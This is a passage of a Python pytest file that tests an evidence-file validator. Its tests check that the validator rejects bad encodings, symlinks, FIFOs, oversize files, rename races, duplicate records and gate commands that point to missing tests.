    target = tmp_path / ADAPTER_APPROVAL_PATH
    target.parent.mkdir(parents=True)
    target.write_bytes(b"\xff\xfe\n")

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert "UTF-8" in report.adapter_approvals.issues[0].message


def test_symlink_repository_root_is_rejected_without_absolute_path_leak(tmp_path: Path) -> None:
    actual_root = tmp_path / "actual"
    actual_root.mkdir()
    linked_root = tmp_path / "linked"
    linked_root.symlink_to(actual_root, target_is_directory=True)

    report = validate_program_evidence(linked_root)
    rendered = json.dumps(report.as_dict(), ensure_ascii=False)

    assert not report.is_valid
    assert str(tmp_path) not in rendered


@pytest.mark.parametrize("unsafe_kind", ["symlink", "fifo", "oversize"])
def test_fixed_evidence_files_reject_unsafe_file_types_and_size(
    tmp_path: Path,
    unsafe_kind: str,
) -> None:
    target = tmp_path / ADAPTER_APPROVAL_PATH
    target.parent.mkdir(parents=True)
    if unsafe_kind == "symlink":
        outside = tmp_path / "outside.jsonl"
        outside.write_text("\n", encoding="utf-8")
        target.symlink_to(outside)
    elif unsafe_kind == "fifo":
        os.mkfifo(target)
    else:
        with target.open("wb") as handle:
            handle.truncate(MAX_EVIDENCE_FILE_BYTES + 1)

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert report.adapter_approvals.accepted_count == 0
    assert report.adapter_approvals.issues


def test_rename_race_is_detected(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    target = _write_jsonl(tmp_path, ADAPTER_APPROVAL_PATH, [])
    replaced = target.with_name("replaced.jsonl")
    original_read = secure_io_module.os.read
    swapped = False

    def swap_after_read(file_descriptor: int, count: int) -> bytes:
        nonlocal swapped
        payload = original_read(file_descriptor, count)
        if not swapped:
            swapped = True
            target.rename(replaced)
            target.write_text("\n", encoding="utf-8")
        return payload

    monkeypatch.setattr(secure_io_module.os, "read", swap_after_read)

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    assert any(
        "교체" in issue.message or "변경" in issue.message
        for issue in report.adapter_approvals.issues
    )


def test_duplicate_record_identity_and_command_result_mismatch_are_rejected(
    tmp_path: Path,
) -> None:
    session = _session_record(tmp_path)
    session["commands"][0]["exit_code"] = 3
    _write_jsonl(tmp_path, EXTERNAL_SESSION_PATH, [session, session])

    report = validate_program_evidence(tmp_path)

    assert not report.is_valid
    messages = " ".join(issue.message for issue in report.external_user_sessions.issues)
    assert "exit_code" in messages
    assert "중복" in messages


# 아직 구현되지 않은 gate 계약 테스트. 지금은 없다. 새 계약을 먼저 선언할 때만 여기에 적는다.
PLANNED_GATE_TEST_PATHS: frozenset[str] = frozenset()


def test_canonical_gate_commands_only_reference_existing_or_declared_planned_tests() -> None:
    project_root = Path(__file__).resolve().parents[1]
    referenced = {
        token
        for command in evidence_module.CANONICAL_GATE_COMMANDS.values()
        for token in command.split()
        if token.startswith(("tests/", "scripts/"))
    }

    missing = {path for path in referenced if not (project_root / path).exists()}

    assert referenced
    assert missing == PLANNED_GATE_TEST_PATHS
